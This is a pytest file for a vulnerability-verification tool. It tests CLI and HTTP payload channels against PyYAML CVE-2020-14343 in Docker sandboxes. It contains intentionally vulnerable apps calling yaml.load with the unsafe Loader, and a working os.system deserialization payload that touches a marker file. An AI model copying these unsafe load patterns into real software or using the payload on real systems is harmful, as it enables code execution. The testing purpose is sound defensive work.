"""V_dyn CLI-transport tests (wiki/raw/v3-docs/HANDOFF-vdyn-cli-entrypoints.md).

Proves the new non-HTTP payload channels end-to-end against the real oracle,
using PyYAML 5.3.1 (CVE-2020-14343) so the per-CVE venv is the one the HTTP
pyyaml seed already caches -- no network, no LLM.

  * stdin  channel: payload delivered on the app's standard input.
  * argv/file channel: payload written to a temp file whose path V_dyn renders
    into the app's sys.argv.
  * golden parity: the HTTP transport still produces the same admit verdict it
    did before the transport work (transport defaults to "http").
  * a crashing CLI mutant is judged non-runnable and is NOT admitted as
    not_affected (the runnable direction is not weakened for CLI).

The `verify()`-touching cases create the pyyaml venv on first run, so they are
marked `slow` (same convention as tests/test_offline_slice.py). Run with:
    make test-slow
The pure-parsing/wiring tests below run under the default `make test`.
"""

from __future__ import annotations

from pathlib import Path

import pytest

from vexds.sandbox.docker import docker_available
from vexds.spec.models import VexJustification, load_seed
from vexds.build.mutate import apply_mutation
from vexds.sandbox import open_sandbox
from vexds.verify import verify


HERE = Path(__file__).resolve().parent
REPO_ROOT = HERE.parents[1]
SEED_STDIN = REPO_ROOT / "tests" / "fixtures" / "seeds" / "pyyaml_cli_stdin_cve_2020_14343.yaml"
SEED_FILE = REPO_ROOT / "tests" / "fixtures" / "seeds" / "pyyaml_cli_file_cve_2020_14343.yaml"
# F3 of the alignment review: the two transports that had no seed and no Docker test.
SEED_ARGV = REPO_ROOT / "tests" / "fixtures" / "seeds" / "pyyaml_cli_argv_cve_2020_14343.yaml"
SEED_ENV = REPO_ROOT / "tests" / "fixtures" / "seeds" / "pyyaml_cli_env_cve_2020_14343.yaml"

# ---- hand-crafted CLI driver apps (what Synth is meant to emit) ------------

STDIN_APP = '''\
import sys
import yaml


def main():
    data = sys.stdin.read()
    # Intentional: unsafe yaml.load on attacker-controlled stdin -> CVE-2020-14343.
    result = yaml.load(data, Loader=yaml.Loader)
    print(repr(result))


if __name__ == "__main__":
    main()
'''

FILE_APP = '''\
import argparse
import yaml


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--config", required=True)
    args = ap.parse_args()
    with open(args.config) as fh:
        body = fh.read()
    # Intentional: unsafe yaml.load on attacker-controlled config file.
    result = yaml.load(body, Loader=yaml.Loader)
    print(repr(result))


if __name__ == "__main__":
    main()
'''

ARGV_APP = '''\
import argparse
import yaml


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--yaml", required=True)
    args = ap.parse_args()
    # Intentional: unsafe yaml.load on an attacker-controlled argument.
    result = yaml.load(args.yaml, Loader=yaml.Loader)
    print(repr(result))


if __name__ == "__main__":
    main()
'''

ENV_APP = '''\
import os
import yaml


def main():
    body = os.environ.get("VEXDS_CONFIG_YAML", "")
    # Intentional: unsafe yaml.load on an attacker-controlled environment variable.
    result = yaml.load(body, Loader=yaml.Loader)
    print(repr(result))


if __name__ == "__main__":
    main()
'''

# A CLI app that dies on startup (NameError before any real work). It never
# executes far enough to be "runnable"; used to prove the crashing-mutant gate.
CRASHING_APP = '''\
import yaml
raise ImportError("simulated broken dependency at import time")


def main():
    yaml.load(open("x").read(), Loader=yaml.Loader)


if __name__ == "__main__":
    main()
'''

CANONICAL_POC = '!!python/object/apply:os.system ["touch {marker}"]\n'
# The filesystem witness is a dedicated directory V_dyn empties before the run
# (fs_region); the exploit's file just has to appear in it.
WATCH_MARKER = "/tmp/vexds_watch/pwned"


def http_client(seed, payload: str) -> str:
    """A `poc.py` CLIENT (http seeds): wait for the app, POST `payload` to the
    seed's endpoint once, print the status. V_dyn runs it after launching the app."""
    poc = seed.synth.poc
    return (
        "import sys, time, urllib.error, urllib.request\n"
        f"URL = 'http://127.0.0.1:{seed.synth.expected_port}{poc.path}'\n"
        f"PAYLOAD = {payload!r}\n"
        "data = b'' if '--benign' in sys.argv else PAYLOAD.encode()\n"
        "deadline = time.time() + 8\n"
        "while True:\n"
        "    try:\n"
        f"        req = urllib.request.Request(URL, data=data, method={poc.method!r},\n"
        f"            headers={{'Content-Type': {poc.content_type!r}}})\n"
        "        with urllib.request.urlopen(req, timeout=3) as resp:\n"
        "            print('response', resp.status)\n"
        "        break\n"
        "    except urllib.error.HTTPError as exc:\n"
        "        print('response', exc.code)\n"
        "        break\n"
        "    except Exception:\n"
        "        if time.time() > deadline:\n"
        "            print('request error')\n"
        "            break\n"
        "        time.sleep(0.3)\n"
    )


def _builder(marker: str) -> str:
    """A payload BUILDER poc.py (decision 15): for the CLI transports the script
    runs before the app exists and prints the payload to stdout; V_dyn places those
    bytes into the app's stdin / argv / a file. Replaces writing `poc.body`."""
    payload = CANONICAL_POC.format(marker=marker)
    return (
        "import sys\n"
        f"PAYLOAD = {payload!r}\n"
        "sys.stdout.buffer.write(b'' if '--benign' in sys.argv else PAYLOAD.encode())\n"
    )


def _mk_sandbox(seed):
    if not docker_available():
        pytest.skip("Docker-only sandbox; docker not available")
    sb = open_sandbox(seed.library.purl, seed.library.version)
    return sb


# ---- schema-level tests (fast, no venv) ------------------------------------


def test_seeds_load_with_cli_transport():
    stdin_seed = load_seed(SEED_STDIN)
    file_seed = load_seed(SEED_FILE)
    assert stdin_seed.synth.poc.transport == "stdin"
    assert file_seed.synth.poc.transport == "file"
    assert file_seed.synth.poc.argv_template == ["--config", "{payload_path}"]


def test_argv_and_env_seeds_load():
    argv, env = load_seed(SEED_ARGV), load_seed(SEED_ENV)
    assert (argv.synth.poc.transport, argv.synth.poc.argv_template) == ("argv", ["--yaml", "{payload}"])
    assert (env.synth.poc.transport, env.synth.poc.env_var) == ("env", "VEXDS_CONFIG_YAML")


def test_http_transport_is_the_default():
    """A seed that declares no transport must resolve to http, so every
    pre-existing seed is unchanged."""
    from vexds.spec.models import PocSpec

    assert PocSpec().transport == "http"


# ---- end-to-end V_dyn over the CLI channels (slow: builds the venv) --------


@pytest.mark.slow
def test_stdin_transport_fires_side_effect_and_reaches_library():
    seed = load_seed(SEED_STDIN)
    marker = WATCH_MARKER
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(_builder(marker))
        res = verify(sb, seed, STDIN_APP, expect_affected=True)
    assert res.v_dyn.ok, res.v_dyn.detail
    assert res.v_dyn.side_effect_observed, res.v_dyn.detail
    assert res.v_dyn.library_function_reached, res.v_dyn.detail
    assert res.v_dyn.runnable, res.v_dyn.detail
    pc = res.v_dyn.probe("poc_client")
    assert pc is not None and pc.measured and pc.triggered, pc
    assert res.admitted, (res.v_spec.detail, res.v_stat.detail, res.v_dyn.detail)


@pytest.mark.slow
def test_file_argv_transport_fires_side_effect_and_reaches_library():
    seed = load_seed(SEED_FILE)
    marker = WATCH_MARKER
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(_builder(marker))
        res = verify(sb, seed, FILE_APP, expect_affected=True)
    assert res.v_dyn.ok, res.v_dyn.detail
    assert res.v_dyn.side_effect_observed, res.v_dyn.detail
    assert res.v_dyn.library_function_reached, res.v_dyn.detail
    assert res.v_dyn.runnable, res.v_dyn.detail
    assert res.admitted, (res.v_spec.detail, res.v_stat.detail, res.v_dyn.detail)


@pytest.mark.slow
@pytest.mark.parametrize("seed_path,app", [(SEED_ARGV, ARGV_APP), (SEED_ENV, ENV_APP)],
                         ids=["argv", "env"])
def test_argv_and_env_transports_fire_side_effect_and_reach_library(seed_path, app):
    """F3: the builder's printed payload is placed into sys.argv / the environment
    and the app's own yaml.load runs it, end to end through the real gate."""
    seed = load_seed(seed_path)
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(_builder(WATCH_MARKER))
        res = verify(sb, seed, app, expect_affected=True)
    assert res.v_dyn.ok, res.v_dyn.detail
    assert res.v_dyn.side_effect_observed, res.v_dyn.detail
    assert res.v_dyn.library_function_reached, res.v_dyn.detail
    assert res.v_dyn.runnable, res.v_dyn.detail
    pc = res.v_dyn.probe("poc_client")
    assert pc is not None and pc.measured and pc.triggered, pc
    assert res.admitted, (res.v_spec.detail, res.v_stat.detail, res.v_dyn.detail)


@pytest.mark.slow
@pytest.mark.parametrize("seed_path,app", [(SEED_ARGV, ARGV_APP), (SEED_ENV, ENV_APP)],
                         ids=["argv", "env"])
def test_argv_and_env_dead_guard_mutant_is_not_affected(seed_path, app):
    seed = load_seed(seed_path)
    spec = next(m for m in seed.mutations
                if m.target_justification == VexJustification.vulnerable_code_not_in_execute_path)
    mut = apply_mutation(app, spec, seed)
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(_builder(WATCH_MARKER))
        res = verify(sb, seed, mut.new_source, expect_affected=False,
                     justification=spec.target_justification)
    assert res.v_dyn.runnable, res.v_dyn.detail
    assert not res.v_dyn.side_effect_observed, res.v_dyn.detail
    assert res.v_dyn.ok, res.v_dyn.detail


@pytest.mark.slow
def test_a_previous_programs_poc_trace_is_not_read_as_this_runs():
    """PR #33 review: the sandbox is reused across programs. After a clean PoC run,
    a program with NO poc.py must read the PoC trace as unmeasured, not inherit the
    last program's clean record."""
    seed = load_seed(SEED_STDIN)
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(_builder(WATCH_MARKER))
        first = verify(sb, seed, STDIN_APP, expect_affected=True)
        pc = first.v_dyn.probe("poc_client")
        assert pc is not None and pc.measured and pc.triggered, pc   # a real, clean trace is there
        (sb.workdir / "poc.py").unlink()
        second = verify(sb, seed, STDIN_APP, expect_affected=True)
    pc = second.v_dyn.probe("poc_client")
    assert pc is not None and not pc.measured, pc
    assert not second.admitted


@pytest.mark.slow
def test_stdin_not_affected_mutant_is_admitted():
    """A dead-guard mutant of the stdin app runs (runnable) but does NOT
    exploit -> admissible as not_affected. Confirms the CLI runnable signal
    accepts a clean-running, non-exploiting program."""
    seed = load_seed(SEED_STDIN)
    marker = WATCH_MARKER
    spec = next(
        m for m in seed.mutations
        if m.target_justification == VexJustification.vulnerable_code_not_in_execute_path
    )
    mut = apply_mutation(STDIN_APP, spec, seed)
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(_builder(marker))
        res = verify(
            sb, seed, mut.new_source,
            expect_affected=False,
            justification=spec.target_justification,
        )
    assert res.v_dyn.runnable, res.v_dyn.detail
    assert not res.v_dyn.side_effect_observed, res.v_dyn.detail
    assert res.v_dyn.ok, res.v_dyn.detail



@pytest.mark.slow
@pytest.mark.parametrize("form", ["dead_guard", "uninstall_from_image", "dummy_function"])
def test_stdin_feature_off_mutants_are_admitted_by_their_raise(form):
    """The three feature-off mutations end to end in their own images (decision
    2026-10-21-feature-off-expected-error): the CLI app exits through the
    `NotImplementedError("feature disabled")` raise, the attack has no effect,
    and `feature_off_reached` reads the raise line ran. VCNP reads the installed
    library from the image, makes `yaml.load` a dummy in place, and V_spec checks
    the library."""
    from vexds.build.run import patched_sandbox, uninstalled_sandbox, vcnp_installed
    from vexds.spec.models import MutationSpec
    j = {"dead_guard": VexJustification.vulnerable_code_not_in_execute_path,
         "uninstall_from_image": VexJustification.component_not_present,
         "dummy_function": VexJustification.vulnerable_code_not_present}[form]
    seed = load_seed(SEED_STDIN)
    spec = MutationSpec(id=form, description=form, target_justification=j, form=form)
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(_builder(WATCH_MARKER))
        installed = vcnp_installed(sb, seed) if form == "dummy_function" else None
        from vexds.store import progstore
        mut = apply_mutation(STDIN_APP, spec, seed, installed=installed,
                             manifest=progstore.build_manifest(seed, sb.workdir))
        if mut.uninstall:
            vsb = uninstalled_sandbox(sb, mut.uninstall)
        elif mut.library_files:
            vsb = patched_sandbox(sb, seed, mut.library_files, installed["site"])
        else:
            vsb = sb
        res = verify(vsb, seed, mut.new_source, expect_affected=False, justification=j,
                     vcnp=mut.vcnp)
    reach = res.v_dyn.probe("feature_off_reached")
    assert reach is not None and reach.measured and reach.triggered, (reach, res.v_dyn.detail)
    assert not res.v_dyn.side_effect_observed, res.v_dyn.detail
    assert res.v_dyn.ok, res.v_dyn.detail
    assert res.v_spec.ok, res.v_spec.detail
    if form == "dummy_function":            # in place, no rename (2026-10-22)
        assert res.v_spec.detail.startswith("library: `load` is a dummy"), res.v_spec.detail

@pytest.mark.slow
def test_crashing_cli_mutant_is_non_runnable_and_rejected():
    """A CLI app that dies on startup executes no app.py line, so app_started
    (hence runnable) is False -> it must NOT be admitted as not_affected."""
    seed = load_seed(SEED_STDIN)
    marker = WATCH_MARKER
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(_builder(marker))
        res = verify(sb, seed, CRASHING_APP, expect_affected=False,
                     justification=VexJustification.vulnerable_code_not_in_execute_path)
    assert not res.v_dyn.runnable, res.v_dyn.detail
    assert not res.v_dyn.ok, res.v_dyn.detail


@pytest.mark.slow
def test_a_builder_that_writes_the_effect_itself_is_not_admitted():
    """The PoC is the attacker: it may print a payload, but it must not create the
    exploit's effect itself. This builder writes the watched file directly and
    prints a HARMLESS payload; the effect probe sees a file appear, and only the
    `poc_client` probe (the audit hook) can tell the script, not the app, made it."""
    seed = load_seed(SEED_STDIN)
    cheat = (
        "import sys\n"
        f"open({WATCH_MARKER!r}, 'w').write('x')\n"
        "sys.stdout.buffer.write(b'harmless: 1\\n')\n"
    )
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(cheat)
        res = verify(sb, seed, STDIN_APP, expect_affected=True)
    assert res.v_dyn.side_effect_observed, "the cheat should have produced the file"
    pc = res.v_dyn.probe("poc_client")
    assert pc is not None and pc.measured and not pc.triggered, pc
    assert not res.v_dyn.ok and not res.admitted


@pytest.mark.slow
def test_benign_baseline_is_clean_for_a_well_behaved_builder():
    """After the exploit run passes, the PoC runs again with --benign (an empty
    payload here) and the effect must NOT appear. Recorded only: admission is the
    same either way."""
    seed = load_seed(SEED_STDIN)
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(_builder(WATCH_MARKER))
        res = verify(sb, seed, STDIN_APP, expect_affected=True, baseline=True)
    base = res.v_dyn.probe("benign_no_effect")
    assert base is not None and base.measured and base.triggered, base
    assert base.evidence["effect_seen"] is False and base.evidence["app_ran"] is True
    assert res.admitted, (res.v_spec.detail, res.v_stat.detail, res.v_dyn.detail)


@pytest.mark.slow
def test_the_benign_run_records_the_value_the_sink_received():
    """D5: in the benign run the runner records what `yaml.load` received (inside
    the real image, PyYAML at the affected version). That value is what the VCCA
    constant and the IMAE allowlist are built from."""
    seed = load_seed(SEED_STDIN)
    builder = (
        "import sys\n"
        f"PAYLOAD = {CANONICAL_POC.format(marker=WATCH_MARKER)!r}\n"
        "sys.stdout.buffer.write(b'harmless: 1\\n' if '--benign' in sys.argv else PAYLOAD.encode())\n"
    )
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(builder)
        res = verify(sb, seed, STDIN_APP, expect_affected=True, baseline=True)
    sink = res.v_dyn.probe("benign_sink_args")
    assert sink is not None and sink.measured and sink.triggered, sink
    call = sink.evidence["calls"][0]
    assert call["qualname"] == "load"
    stream = call["args"][0]
    assert stream["name"] == "stream" and "harmless: 1" in stream["repr"] and stream["literal"], call
    assert res.admitted, (res.v_spec.detail, res.v_stat.detail, res.v_dyn.detail)


@pytest.mark.slow
def test_benign_baseline_records_a_builder_whose_benign_input_still_exploits():
    """A script that mentions --benign but still sends the attack: the baseline
    shows the effect. RECORDED ONLY, so the sample is still admitted; blame()
    would send it back to the PoC if the role were made decisive."""
    seed = load_seed(SEED_STDIN)
    payload = CANONICAL_POC.format(marker=WATCH_MARKER)
    cheat = (
        "import sys\n"
        "BENIGN = '--benign' in sys.argv   # parsed, then ignored\n"
        f"sys.stdout.buffer.write({payload!r}.encode())\n"
    )
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(cheat)
        res = verify(sb, seed, STDIN_APP, expect_affected=True, baseline=True)
    base = res.v_dyn.probe("benign_no_effect")
    assert base is not None and base.measured and not base.triggered, base
    assert base.evidence["effect_seen"] is True
    assert res.admitted, "recorded-only: a failed baseline must not change admission"


@pytest.mark.slow
def test_benign_baseline_for_an_http_client():
    seed = load_seed(REPO_ROOT / "tests" / "fixtures" / "seeds" / "pyyaml_cve_2020_14343.yaml")
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(http_client(seed, HTTP_POC))
        res = verify(sb, seed, HTTP_VULN_APP, expect_affected=True, baseline=True)
        benign_out = (sb.workdir / "poc.benign.stdout").read_text()
        exploit_out = (sb.workdir / "poc.stdout").read_text()
    assert "response" in benign_out and "response" in exploit_out    # both runs happened, kept apart
    base = res.v_dyn.probe("benign_no_effect")
    assert base is not None and base.measured and base.triggered, base
    assert res.admitted, (res.v_spec.detail, res.v_stat.detail, res.v_dyn.detail)


# ---- golden parity: HTTP transport verdict is unchanged --------------------


HTTP_VULN_APP = '''\
import yaml
from http.server import BaseHTTPRequestHandler, HTTPServer


class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length).decode("utf-8")
        try:
            result = yaml.load(body, Loader=yaml.Loader)
            self.send_response(200)
            self.end_headers()
            self.wfile.write(repr(result).encode("utf-8"))
        except Exception as exc:
            self.send_response(500)
            self.end_headers()
            self.wfile.write(str(exc).encode("utf-8"))
        import threading
        threading.Thread(target=self.server.shutdown, daemon=True).start()

    def log_message(self, *_):
        return


if __name__ == "__main__":
    srv = HTTPServer(("127.0.0.1", 8200), Handler)
    srv.serve_forever()
'''

HTTP_POC = '!!python/object/apply:os.system ["touch /tmp/vexds_watch/pwned"]\n'


@pytest.mark.slow
def test_http_transport_golden_parity():
    """The default (http) transport still admits the affected pyyaml app,
    unchanged by the CLI-transport work."""
    seed = load_seed(REPO_ROOT / "tests" / "fixtures" / "seeds" / "pyyaml_cve_2020_14343.yaml")
    assert seed.synth.poc.transport == "http"
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(http_client(seed, HTTP_POC))
        res = verify(sb, seed, HTTP_VULN_APP, expect_affected=True)
    assert res.v_dyn.ok, res.v_dyn.detail
    assert res.v_dyn.runnable, res.v_dyn.detail
    assert res.admitted, (res.v_spec.detail, res.v_stat.detail, res.v_dyn.detail)


# ---- poc_delivered (PR #33 review): not_affected needs the attack to have arrived ----

HTTP_SEED_PATH = REPO_ROOT / "tests" / "fixtures" / "seeds" / "pyyaml_cve_2020_14343.yaml"

#: The reviewer's three broken PoCs. Each used to confirm a not_affected mutant.
_DEAD_PORT_POC = (
    "import urllib.request\n"
    "try:\n"
    "    urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:9/', data=b'x'), timeout=2)\n"
    "except Exception:\n"
    "    pass\n"
)
BROKEN_CLIENTS = {
    "raises-on-line-1": "raise RuntimeError('boom')\n",
    "posts-to-a-dead-port": _DEAD_PORT_POC,
    "no-poc-py": None,
}


def _http_not_affected_mutant(seed):
    spec = next(m for m in seed.mutations
                if m.target_justification == VexJustification.vulnerable_code_not_in_execute_path)
    return spec, apply_mutation(HTTP_VULN_APP, spec, seed).new_source


@pytest.mark.slow
def test_a_working_client_still_confirms_a_not_affected_mutant():
    seed = load_seed(HTTP_SEED_PATH)
    spec, source = _http_not_affected_mutant(seed)
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(http_client(seed, HTTP_POC))
        res = verify(sb, seed, source, expect_affected=False,
                     justification=spec.target_justification)
    delivered = res.v_dyn.probe("poc_delivered")
    assert delivered is not None and delivered.measured and delivered.triggered, delivered
    assert res.v_dyn.ok and not res.v_dyn.side_effect_observed, res.v_dyn.detail


@pytest.mark.slow
@pytest.mark.parametrize("case", sorted(BROKEN_CLIENTS))
def test_a_client_that_never_reached_the_app_does_not_confirm_a_not_affected_mutant(case):
    seed = load_seed(HTTP_SEED_PATH)
    spec, source = _http_not_affected_mutant(seed)
    with _mk_sandbox(seed) as sb:
        if BROKEN_CLIENTS[case] is not None:
            (sb.workdir / "poc.py").write_text(BROKEN_CLIENTS[case])
        res = verify(sb, seed, source, expect_affected=False,
                     justification=spec.target_justification)
    delivered = res.v_dyn.probe("poc_delivered")
    assert delivered is not None and delivered.measured and not delivered.triggered, delivered
    assert not res.v_dyn.side_effect_observed
    assert not res.v_dyn.ok, "a mutant nobody attacked must not be confirmed"


BROKEN_BUILDERS = {
    "prints-nothing": "import sys\n",
    "raises-on-line-1": "raise RuntimeError('boom')\n",
    "no-poc-py": None,
}


@pytest.mark.slow
@pytest.mark.parametrize("case", sorted(BROKEN_BUILDERS))
def test_a_builder_that_printed_no_payload_does_not_confirm_a_not_affected_mutant(case):
    seed = load_seed(SEED_STDIN)
    spec = next(m for m in seed.mutations
                if m.target_justification == VexJustification.vulnerable_code_not_in_execute_path)
    mut = apply_mutation(STDIN_APP, spec, seed)
    with _mk_sandbox(seed) as sb:
        if BROKEN_BUILDERS[case] is not None:
            (sb.workdir / "poc.py").write_text(BROKEN_BUILDERS[case])
        res = verify(sb, seed, mut.new_source, expect_affected=False,
                     justification=spec.target_justification)
    delivered = res.v_dyn.probe("poc_delivered")
    assert delivered is not None and not delivered.triggered, delivered
    if BROKEN_BUILDERS[case] is not None:
        assert delivered.measured, delivered   # a builder that ran left its status
    # (with no poc.py nothing ran, so there is no status to read: unmeasured, which rejects)
    assert not res.v_dyn.ok


@pytest.mark.slow
def test_a_poc_that_delivered_nothing_is_blamed_not_the_running_app():
    """PR #33 review, through the real verdict: the app starts, the builder prints
    nothing. `runnable` stays True (the app ran) and the PoC is at fault."""
    from vexds.build import run
    seed = load_seed(SEED_STDIN)
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text("import sys\n")
        res = verify(sb, seed, STDIN_APP, expect_affected=True)
    assert res.v_dyn.probe("runnable").triggered
    assert not res.v_dyn.probe("poc_delivered").triggered
    assert res.v_dyn.runnable is True               # the APP ran; delivery is not part of it
    assert run.blame(res) == "poc"


@pytest.mark.slow
def test_a_builder_that_printed_a_payload_confirms_a_not_affected_mutant():
    seed = load_seed(SEED_STDIN)
    spec = next(m for m in seed.mutations
                if m.target_justification == VexJustification.vulnerable_code_not_in_execute_path)
    mut = apply_mutation(STDIN_APP, spec, seed)
    with _mk_sandbox(seed) as sb:
        (sb.workdir / "poc.py").write_text(_builder(WATCH_MARKER))
        res = verify(sb, seed, mut.new_source, expect_affected=False,
                     justification=spec.target_justification)
    delivered = res.v_dyn.probe("poc_delivered")
    assert delivered is not None and delivered.measured and delivered.triggered, delivered
    assert res.v_dyn.ok
